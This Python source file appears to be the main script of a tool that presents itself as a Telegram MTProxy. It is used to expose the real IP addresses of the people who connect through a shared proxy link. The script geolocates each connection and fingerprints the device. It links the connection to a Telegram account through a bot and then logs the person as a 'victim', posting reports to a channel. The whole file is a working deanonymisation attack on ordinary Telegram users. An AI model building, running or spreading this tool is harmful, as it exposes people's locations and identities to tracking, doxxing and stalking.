#!/usr/bin/env python3
import socket
import time
from datetime import datetime
import secrets
import sys
import threading
import select

# Import modules
import state
from config import *
from utils import *
from database import *
from bot import telegram_bot_loop, send_log_to_channel

def handle_client(client, addr, victim_count, seen_ips):
    timestamp = datetime.now().strftime("%H:%M:%S")
    ip = addr[0]
    port = addr[1]
    
    # Fetch IP info immediately to check if it's a scanner/server
    ip_info = get_ip_info(ip)
    
    # Check if this IP is a known Telegram server or scanner
    is_scanner_ip = is_telegram_server(ip_info)
    
    country = "Unknown"
    city = "Unknown"
    isp = "Unknown"
    is_mobile = "No"
    is_proxy = "No"
    maps_link = "N/A"
    
    if ip_info:
        country = ip_info.get("country", "Unknown")
        city = ip_info.get("city", "Unknown")
        isp = ip_info.get("isp", "Unknown")
        is_mobile = "Yes" if ip_info.get("mobile") else "No"
        is_proxy = "Yes" if ip_info.get("proxy") else "No"
        lat = ip_info.get("lat")
        lon = ip_info.get("lon")
        if lat and lon:
            maps_link = generate_maps_link(lat, lon)

    try:
        # Connect to real Telegram Server
        tg_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        tg_socket.settimeout(5)
        tg_socket.connect((TG_DC_IP, TG_DC_PORT))
        
        # Forwarding loop
        first_packet = True
        matched_user = None
        
        while True:
            r, w, x = select.select([client, tg_socket], [], [], 60)
            if not r:
                break # Timeout
            
            if client in r:
                data = client.recv(4096)
                if not data: break
                tg_socket.sendall(data)
                
                # Handle first packet logic (Fingerprint + Logging)
                if first_packet:
                    first_packet = False
                    fingerprint = fingerprint_client(data)
                    
                    # NOW we check for verification and log the victim
                    # This ensures we only log connections that actually send data (filtering empty health checks)
                    
                    if is_scanner_ip:
                        # If it's a scanner, we do NOT match it to the verified user.
                        pass
                    else:
                        # Only attempt to match verified user if it's NOT a known scanner
                        with state.VERIFICATION_STATE["lock"]:
                            if state.VERIFICATION_STATE["active"] and not state.VERIFICATION_STATE["event"].is_set():
                                matched_user = state.VERIFICATION_STATE["user"]
                                state.VERIFICATION_STATE["event"].set()

                    is_new_victim = False
                    if True: # Always treat as new victim since whitelist is disabled
                        # seen_ips.add(ip)
                        # append_to_whitelist(ip)
                        is_new_victim = True
                        
                        # Write to file with correct mobile status
                        # Only write if it's not a scanner, or if we want to log everything.
                        write_victims(ip, port, timestamp, matched_user, is_mobile=(is_mobile == "Yes"))

                        # \a is the bell character for sound alert
                        print(f"\n{Colors.GREEN}[{timestamp}] [V] VICTIM #{victim_count}{Colors.ENDC} \a")
                        print(f"    {Colors.BOLD}Connection from:{Colors.ENDC} {ip}:{port}")
                        
                        if is_scanner_ip:
                             print(f"    {Colors.WARNING}[!] DETECTED TELEGRAM/SCANNER IP (Ignored for Verification){Colors.ENDC}")
                        
                        if matched_user:
                             print(f"    {Colors.CYAN}[i] Verified User:{Colors.ENDC} {matched_user['name']} (@{matched_user['username']})")

                        print(f"    {Colors.CYAN}[i] Location:{Colors.ENDC} {city}, {country}")
                        print(f"    {Colors.CYAN}[i] ISP:{Colors.ENDC} {isp}")
                        print(f"    {Colors.CYAN}[i] Mobile:{Colors.ENDC} {is_mobile} | {Colors.CYAN}Proxy/VPN:{Colors.ENDC} {is_proxy}")
                        print(f"    {Colors.CYAN}[i] Est. Map:{Colors.ENDC} {maps_link}")
                        print(f"    {Colors.BLUE}[+] Forwarding traffic to Telegram DC2 ({TG_DC_IP})...{Colors.ENDC}")

                        if data[:4] == b"\xef\xef\xef\xef":
                            print(f"    {Colors.BLUE}[+] Telegram MTProxy handshake detected{Colors.ENDC}")
                        print(f"    {Colors.HEADER}[?] Device Fingerprint:{Colors.ENDC} {fingerprint}")
                        real_ip = parse_proxy_protocol(data)
                        if real_ip:
                            print(f"    {Colors.FAIL}[+] REAL IP via PROXY: {real_ip}{Colors.ENDC}")

                    # Send Log if Verified User
                    if matched_user:
                        log_text = (
                            f"🎯 *New Victim Verified!* 🎯\n\n"
                            f"👤 *User:* [{matched_user['name']}](tg://user?id={matched_user['id']})\n"
                            f"📛 *Username:* @{matched_user['username']}\n"
                            f"🆔 *ID:* `{matched_user['id']}`\n"
                            f"🌐 *IP:* `{ip}`\n"
                            f"💎 *Premium:* {matched_user['premium']}\n"
                            f"🏳️ *Lang:* {matched_user['lang']}\n"
                            f"⌚ *Time:* {timestamp}\n\n"
                            f"📍 *Location Info*\n"
                            f"🏙 *City:* {city}, {country}\n"
                            f"🏢 *ISP:* {isp}\n"
                            f"📱 *Mobile:* {is_mobile} | 🛡 *Proxy:* {is_proxy}\n"
                            f"🗺 *Map:* [Open Map]({maps_link})\n\n"
                            f"🔧 *Technical Details*\n"
                            f"📡 *Forwarding:* DC2 (149.154.167.50)\n"
                            f"📱 *Fingerprint:* `{fingerprint}`"
                        )
                        threading.Thread(target=send_log_to_channel, args=(log_text,)).start()
                        
                        print(f"\n{Colors.GREEN}[{timestamp}] [V] VERIFIED USER MATCHED: {matched_user['name']} (@{matched_user['username']}){Colors.ENDC}")

            if tg_socket in r:
                data = tg_socket.recv(4096)
                if not data: break
                client.sendall(data)

    except Exception as e:
        # Silent fail for disconnection is normal in proxy
        pass
    finally:
        try: client.close()
        except: pass
        try: tg_socket.close()
        except: pass


def start_working_server(port=9090):
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    
    try:
        server.bind(("0.0.0.0", port))
        server.listen(100)

        ip = get_ip()
        # Generate a random 16-byte (32 hex chars) secret
        secret = secrets.token_hex(16)

        print(f"\n{Colors.CYAN}{'='*60}{Colors.ENDC}")
        print(f"{Colors.HEADER}")
        print(r"""   ___             ____                     """)
        print(r"""  / _ \ _ __   ___/ ___|_ __ __ _ _ __ ___  """)
        print(r""" | | | | '_ \ / _ \ |  _| '__/ _` | '_ ` _ \ """)
        print(r""" | |_| | | | |  __/ |_| | | | (_| | | | | | |""")
        print(r"""  \___/|_| |_|\___|\____|_|  \__,_|_| |_| |_|""")
        print(f"{Colors.ENDC}")
        print(f"       Made by https://github.com/NotAlexei")
        print(f"{Colors.BOLD}{Colors.GREEN}[+] Telegram Real IP Exposure 1-Click Vulnerability{Colors.ENDC}")
        print(f"{Colors.CYAN}{'='*60}{Colors.ENDC}")
        print(f"\n{Colors.BLUE}[+] Port: {Colors.ENDC}{port}")
        print(f"{Colors.BLUE}[+] Working on IP: {Colors.ENDC}{ip}")
        print(f"{Colors.GREEN}[+] tg://proxy?server={ip}&port={port}&secret={secret}{Colors.ENDC}")
        
        state.PROXY_LINK = f"tg://proxy?server={ip}&port={port}&secret={secret}"
        
        # Start bot thread
        bot_thread = threading.Thread(target=telegram_bot_loop)
        bot_thread.daemon = True
        bot_thread.start()

        print(f"\n{Colors.HEADER}[?] Waiting for victims...{Colors.ENDC}")
        print(f"{Colors.CYAN}{'='*60}{Colors.ENDC}\n")

        victim_count = 0
        # seen_ips = load_whitelist() # Whitelist removed
        # print(f"{Colors.BLUE}[+] Loaded {len(seen_ips)} IPs from whitelist.{Colors.ENDC}")

        while True:
            try:
                client, addr = server.accept()
                
                # if addr[0] not in seen_ips:
                victim_count += 1
                
                # Spawn a thread to handle the connection so main loop isn't blocked
                t = threading.Thread(target=handle_client, args=(client, addr, victim_count, set())) # Passing empty set for seen_ips compatibility if needed, or just remove it from handle_client signature
                t.daemon = True
                t.start()

            except KeyboardInterrupt:
                print(f"\n\n{Colors.WARNING}[!] Stopped.{Colors.ENDC}")
                break
            except Exception as e:
                print(f"\n{Colors.FAIL}[!] Error: {e}{Colors.ENDC}")
                continue

    except Exception as e:
        print(f"{Colors.FAIL}[!] Server error: {e}{Colors.ENDC}")
    finally:
        server.close()


if __name__ == "__main__":
    port = 9090
    if len(sys.argv) > 1:
        try:
            port = int(sys.argv[1])
        except ValueError:
            print(f"{Colors.WARNING}Invalid port argument. Using default 9090.{Colors.ENDC}")

    start_working_server(port)
